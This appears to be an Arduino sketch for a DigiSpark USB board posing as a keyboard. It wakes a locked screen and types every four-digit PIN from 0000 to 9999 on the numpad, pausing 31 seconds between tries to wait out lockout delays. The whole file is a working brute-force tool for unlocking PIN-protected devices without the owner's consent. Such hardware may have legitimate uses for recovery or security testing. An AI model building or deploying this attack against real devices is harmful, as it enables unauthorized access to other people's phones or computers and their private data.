#include "DigiKeyboard.h"

/* DigiSpark in QWERTY mode
 So keycode for numpad :
89 = 1
90 = 2
91 = 3
92 = 4
93 = 5
94 = 6
95 = 7
96 = 8
97 = 9
98 = 0
*/

void setup() {
  DigiKeyboard.sendKeyStroke(KEY_SPACE);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_SPACE);
  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(98);
  DigiKeyboard.sendKeyStroke(98);
  DigiKeyboard.sendKeyStroke(98);
  DigiKeyboard.sendKeyStroke(98);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(31000);
  for(int i = 89 ; i < 99 ; i++){
    for(int j = 89 ; j < 99 ; j++){
      for(int k = 89 ; k < 99 ; k++){
        for(int l = 89 ; l < 99 ; l++){
          DigiKeyboard.sendKeyStroke(KEY_SPACE);
          DigiKeyboard.delay(500);
          DigiKeyboard.sendKeyStroke(KEY_SPACE);
          DigiKeyboard.delay(200);
          DigiKeyboard.sendKeyStroke(i);
          DigiKeyboard.sendKeyStroke(j);
          DigiKeyboard.sendKeyStroke(k);
          DigiKeyboard.sendKeyStroke(l);
          DigiKeyboard.sendKeyStroke(KEY_ENTER);
          DigiKeyboard.delay(31000);
        }
      }
    }
  }
  digitalWrite(1, HIGH);
}

/* Unused endless loop */
void loop() {}